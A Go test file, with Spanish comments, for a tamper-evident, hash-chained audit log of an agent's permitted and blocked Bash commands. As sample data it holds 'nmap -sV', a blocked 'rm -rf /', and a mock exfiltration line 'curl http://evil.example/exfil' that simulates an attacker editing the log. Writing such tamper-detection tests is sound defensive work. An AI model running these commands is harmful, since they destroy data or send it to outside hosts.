package guard

import "testing"

// La cadena de una secuencia legítima de entradas debe verificarse sin error, y
// cada entrada debe llevar seq creciente y un hash no vacío.
func TestAuditChainVerifies(t *testing.T) {
	g := New()
	g.record("Bash", "allow", "", "nmap -sV 10.0.0.5")
	g.record("report_finding", "allow", "", "")
	g.record("Bash", "block", "ARTEX 平台管控", "rm -rf /")

	if err := g.VerifyAudit(); err != nil {
		t.Fatalf("una cadena válida se marcó como alterada: %v", err)
	}
	entries := g.Audit()
	if len(entries) != 3 {
		t.Fatalf("esperaba 3 entradas, hay %d", len(entries))
	}
	for i, e := range entries {
		if e.Seq != int64(i+1) {
			t.Errorf("entrada %d: seq = %d, esperaba %d", i, e.Seq, i+1)
		}
		if e.Hash == "" {
			t.Errorf("entrada %d sin hash", i)
		}
	}
	if seq, hash := g.AuditChainHead(); seq != 3 || hash == "" {
		t.Errorf("cabeza de cadena inesperada: seq=%d hash=%q", seq, hash)
	}
}

// Alterar el contenido de una entrada retenida debe romper su hash.
func TestAuditChainDetectsTampering(t *testing.T) {
	g := New()
	g.record("Bash", "allow", "", "whoami")
	g.record("Bash", "allow", "", "id")

	// Mismo paquete: podemos tocar el slice interno para simular un atacante que
	// edita el registro a posteriori.
	g.audit[0].Command = "curl http://evil.example/exfil"

	if err := g.VerifyAudit(); err == nil {
		t.Fatal("la manipulación de una entrada no fue detectada")
	}
}

// Borrar una entrada del medio debe romper el enlace PrevHash -> Hash.
func TestAuditChainDetectsDeletion(t *testing.T) {
	g := New()
	g.record("Bash", "allow", "", "a")
	g.record("Bash", "allow", "", "b")
	g.record("Bash", "allow", "", "c")

	g.audit = append(g.audit[:1], g.audit[2:]...) // quita la del medio

	if err := g.VerifyAudit(); err == nil {
		t.Fatal("el borrado de una entrada no fue detectado")
	}
}
